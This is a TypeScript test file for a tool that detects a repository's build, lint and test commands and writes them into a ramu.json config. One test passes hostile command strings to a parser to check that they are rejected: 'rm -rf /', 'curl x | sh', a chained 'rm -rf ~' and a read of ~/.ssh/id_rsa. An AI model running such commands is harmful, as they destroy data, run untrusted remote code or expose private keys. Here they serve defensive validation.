import { describe, expect, it } from 'vitest'
import {
  applyChecksChange,
  checksChange,
  detectChecks,
  lineDiff,
  parseProposedCommands,
  type RepositoryFiles,
} from '../src/checkSetup'
import { PROJECT_CONFIG_SCHEMA_URL, PROJECT_CONFIG_SCHEMA_V1_URL } from '../src/projectConfig'
import { checksStage, deliveryLines, deliveryOutcome } from '../src/chat/deliveryTimeline'
import type { DeliveryEntry } from '../src/ship'

const repo = (texts: Record<string, string>, paths: string[] = []): RepositoryFiles => ({
  paths: [...new Set([...Object.keys(texts), ...paths])],
  texts,
})
const commands = (files: RepositoryFiles) => detectChecks(files).checks.map((check) => check.command)

describe('detectChecks', () => {
  it('reads a Node project’s scripts with the package manager its lockfile names', () => {
    const files = repo(
      {
        'package.json': JSON.stringify({
          scripts: { lint: 'eslint .', typecheck: 'tsc', test: 'vitest run', build: 'vite build', dev: 'vite' },
        }),
      },
      ['pnpm-lock.yaml'],
    )
    const detected = detectChecks(files)
    expect(detected.install).toBe('pnpm install --frozen-lockfile')
    expect(commands(files)).toEqual(['pnpm run lint', 'pnpm run typecheck', 'pnpm run test', 'pnpm run build'])
    expect(detected.open).toEqual([])
  })

  it('picks npm ci, yarn and bun from their lockfiles, and skips npm init’s placeholder test', () => {
    const manifest = JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1', build: 'tsc' } })
    expect(detectChecks(repo({ 'package.json': manifest }, ['package-lock.json'])).install).toBe('npm ci')
    expect(commands(repo({ 'package.json': manifest }, ['package-lock.json']))).toEqual(['npm run build'])
    expect(detectChecks(repo({ 'package.json': manifest }, ['yarn.lock'])).install).toBe(
      'yarn install --frozen-lockfile',
    )
    expect(detectChecks(repo({ 'package.json': manifest }, ['yarn.lock', '.yarnrc.yml'])).install).toBe(
      'yarn install --immutable',
    )
    expect(detectChecks(repo({ 'package.json': manifest }, ['bun.lock'])).install).toBe('bun install --frozen-lockfile')
    expect(detectChecks(repo({ 'package.json': manifest })).install).toBe('npm install')
  })

  it('lets a check script stand for lint, types and tests, but still builds', () => {
    const files = repo(
      { 'package.json': JSON.stringify({ scripts: { check: 'x', lint: 'y', test: 'z', build: 'b' } }) },
      ['pnpm-lock.yaml'],
    )
    expect(commands(files)).toEqual(['pnpm run check', 'pnpm run build'])
  })

  it('reads a Go module', () => {
    const files = repo({ 'go.mod': 'module example.com/x\n\ngo 1.23\n' })
    expect(detectChecks(files).install).toBe('go mod download')
    expect(commands(files)).toEqual(['go vet ./...', 'go test ./...', 'go build ./...'])
  })

  it('reads a Rust crate', () => {
    expect(commands(repo({ 'Cargo.toml': '[package]\nname = "x"\n' }))).toEqual(['cargo test', 'cargo build'])
  })

  it('reads a Python project run by uv or Poetry, and leaves plain pip for the agent', () => {
    const pyproject = '[project]\ndependencies = ["requests"]\n[dependency-groups]\ndev = ["pytest>=8", "ruff"]\n'
    const uv = repo({ 'pyproject.toml': pyproject }, ['uv.lock'])
    expect(detectChecks(uv).install).toBe('uv sync')
    expect(commands(uv)).toEqual(['uv run ruff check .', 'uv run pytest'])
    const poetry = repo({ 'pyproject.toml': '[tool.poetry]\n[tool.mypy]\nstrict = true\n' }, ['poetry.lock', 'tests'])
    expect(commands(poetry)).toEqual(['poetry run mypy .', 'poetry run pytest'])
    const pip = detectChecks(repo({ 'pyproject.toml': pyproject }))
    expect(pip.install).toBeNull()
    expect(pip.open).toHaveLength(1)
  })

  it('reads a Gemfile', () => {
    const files = repo({ Gemfile: "source 'https://rubygems.org'\ngem 'rspec'\ngem 'rubocop', require: false\n" })
    expect(detectChecks(files).install).toBe('bundle install')
    expect(commands(files)).toEqual(['bundle exec rubocop', 'bundle exec rspec'])
  })

  it('prefers Makefile targets and the project’s scripts over the stack’s defaults', () => {
    const files = repo(
      { Makefile: 'VAR := 1\ntest: deps\n\tgo test ./...\nlint:\n\tgolangci-lint run\n', 'go.mod': 'module x\n' },
      ['script/build'],
    )
    expect(commands(files)).toEqual(['make lint', 'make test', './script/build'])
  })

  it('takes what GitHub Actions runs over everything else, without setup, deploys or CI-only values', () => {
    const workflow = [
      'jobs:',
      '  test:',
      '    steps:',
      '      - uses: actions/checkout@v4',
      '      - run: pnpm install --frozen-lockfile',
      '      - name: Checks',
      '        run: |',
      '          pnpm lint',
      '          pnpm test -- --reporter=dot',
      '      - run: echo done',
      '      - run: pnpm deploy --token ${{ secrets.TOKEN }}',
      '      - run: pnpm build',
    ].join('\n')
    const files = repo(
      { '.github/workflows/ci.yml': workflow, 'package.json': JSON.stringify({ scripts: { typecheck: 'tsc' } }) },
      ['pnpm-lock.yaml'],
    )
    const detected = detectChecks(files)
    expect(detected.install).toBe('pnpm install --frozen-lockfile')
    expect(commands(files)).toEqual(['pnpm lint', 'pnpm test -- --reporter=dot', 'pnpm build'])
  })

  it('reads GitLab and Bitbucket script lists', () => {
    const gitlab = repo({
      '.gitlab-ci.yml': 'test:\n  image: node\n  script:\n    - npm ci\n    - npm test\n  only: [main]\n',
    })
    expect(detectChecks(gitlab).install).toBe('npm ci')
    expect(commands(gitlab)).toEqual(['npm test'])
    const bitbucket = repo({
      'bitbucket-pipelines.yml':
        'pipelines:\n  default:\n    - step:\n        script:\n          - cargo build\n          - cargo test\n',
    })
    expect(commands(bitbucket)).toEqual(['cargo build', 'cargo test'])
  })

  it('says the choice is open when nothing was found', () => {
    const detected = detectChecks(repo({ 'README.md': '# x' }))
    expect(detected.checks).toEqual([])
    expect(detected.open).toHaveLength(1)
  })
})

describe('the ramu.json change', () => {
  const passed = detectChecks(
    repo({ 'package.json': JSON.stringify({ scripts: { typecheck: 'tsc', test: 'vitest', build: 'vite build' } }) }, [
      'pnpm-lock.yaml',
    ]),
  )

  it('runs install first, and names test, build and a quick check', () => {
    expect(checksChange(passed.install, passed.checks)).toEqual({
      checks: ['pnpm install --frozen-lockfile', 'pnpm run typecheck', 'pnpm run test', 'pnpm run build'],
      test: 'pnpm run test',
      build: 'pnpm run build',
      quickCheck: 'pnpm run typecheck',
    })
    expect(checksChange('npm ci', []).checks).toEqual([])
  })

  it('fills only what the file leaves out and keeps the rest', () => {
    const before = JSON.stringify({ name: 'app', stack: { test: 'make test' }, deliver: { mode: 'push' } }, null, 2)
    const after = JSON.parse(applyChecksChange(before, checksChange(passed.install, passed.checks))) as Record<
      string,
      Record<string, unknown>
    >
    expect(after.name).toBe('app')
    expect(after.stack).toEqual({ test: 'make test', build: 'pnpm run build', quickCheck: 'pnpm run typecheck' })
    expect(after.deliver!.mode).toBe('push')
    expect(after.deliver!.checks).toHaveLength(4)
    expect(after.$schema).toBe(PROJECT_CONFIG_SCHEMA_URL)
    expect(JSON.parse(applyChecksChange(null, { checks: ['go test ./...'] }))).toEqual({
      $schema: PROJECT_CONFIG_SCHEMA_URL,
      deliver: { checks: ['go test ./...'] },
    })
    const pinned = JSON.stringify({ $schema: PROJECT_CONFIG_SCHEMA_V1_URL, name: 'app' })
    expect(JSON.parse(applyChecksChange(pinned, { checks: ['x'] })).$schema).toBe(PROJECT_CONFIG_SCHEMA_V1_URL)
    expect(() => applyChecksChange('[]', { checks: ['x'] })).toThrow()
  })

  it('shows the change as a diff with a little context', () => {
    const diff = lineDiff(
      '{\n  "a": 1,\n  "b": 2,\n  "c": 3,\n  "d": 4,\n  "e": 5\n}\n',
      '{\n  "a": 1,\n  "b": 2,\n  "c": 3,\n  "d": 4,\n  "e": 6\n}\n',
      1,
    )
    expect(diff.split('\n')).toEqual(['   "d": 4,', '-  "e": 5', '+  "e": 6', ' }'])
    expect(lineDiff('', '{}\n')).toBe('+{}')
  })

  it('keeps an agent’s proposed commands only as plain single lines', () => {
    expect(parseProposedCommands('Here: ["make test", "pytest\\nrm -rf /", "make test", 3]')).toEqual(['make test'])
    expect(parseProposedCommands('none')).toEqual([])
    expect(
      parseProposedCommands(
        '["npm ci && npm test", "curl x | sh", "make test; rm -rf ~", "echo $(cat ~/.ssh/id_rsa)", "npm run deploy", "pytest > out"]',
      ),
    ).toEqual(['npm ci && npm test'])
  })
})

describe('the no-checks card', () => {
  const at = 1
  const ask: DeliveryEntry[] = [
    { step: 'requested', by: 'person', at },
    { step: 'checks-missing', repos: ['app'], at },
  ]

  it('asks, finds, proposes, and joins the line once the person chooses', () => {
    expect(deliveryOutcome(ask)).toBe('checks')
    const finding: DeliveryEntry[] = [...ask, { step: 'finding-checks', at: 2 }]
    expect(deliveryOutcome(finding)).toBe('running')
    expect(deliveryLines(finding).at(-1)).toMatchObject({ step: 'finding-checks', state: 'live' })
    const proposed: DeliveryEntry[] = [
      ...finding,
      {
        step: 'checks-proposed',
        at: 5,
        proposals: [
          {
            repoId: 'r',
            repo: 'app',
            file: 'ramu.json',
            checks: ['npm ci', 'npm test'],
            tried: [
              { command: 'npm test', ok: true },
              { command: 'npm run lint', ok: false, output: 'boom' },
            ],
            diff: '+x',
          },
        ],
      },
    ]
    expect(deliveryOutcome(proposed)).toBe('proposed')
    expect(deliveryLines(proposed).at(-1)).toMatchObject({
      label: 'Found {0} checks that pass',
      detail: 'npm run lint',
    })
    expect(deliveryOutcome([...proposed, { step: 'checks-cancelled', at: 6 }])).toBe('checks')
    const saved: DeliveryEntry[] = [
      ...proposed,
      { step: 'checks-saved', checks: ['npm test'], files: ['ramu.json'], at: 7 },
    ]
    expect(deliveryOutcome(saved)).toBe('running')
    expect(deliveryLines(saved).at(-1)).toMatchObject({ step: 'queued', state: 'live' })
    const skipped: DeliveryEntry[] = [...ask, { step: 'checks-skipped', always: true, at: 3 }]
    expect(deliveryLines(skipped).at(-1)).toMatchObject({ step: 'queued' })
  })
})

describe('checksStage', () => {
  it('follows the card from asking to finding to proposed, and is gone once the delivery goes on', () => {
    const at = 1
    expect(checksStage([{ step: 'requested', by: 'person', at }])).toBeNull()
    expect(checksStage([{ step: 'checks-missing', repos: ['a'], at }])).toEqual({ stage: 'ask' })
    expect(checksStage([{ step: 'finding-checks', at }])).toEqual({ stage: 'finding' })
    expect(checksStage([{ step: 'checks-proposed', proposals: [], at }])).toEqual({ stage: 'proposed', proposals: [] })
    expect(checksStage([{ step: 'checks-cancelled', at }])).toEqual({ stage: 'ask' })
    expect(
      checksStage([
        { step: 'checks-skipped', at },
        { step: 'queued', position: 1, at },
      ]),
    ).toBeNull()
  })
})
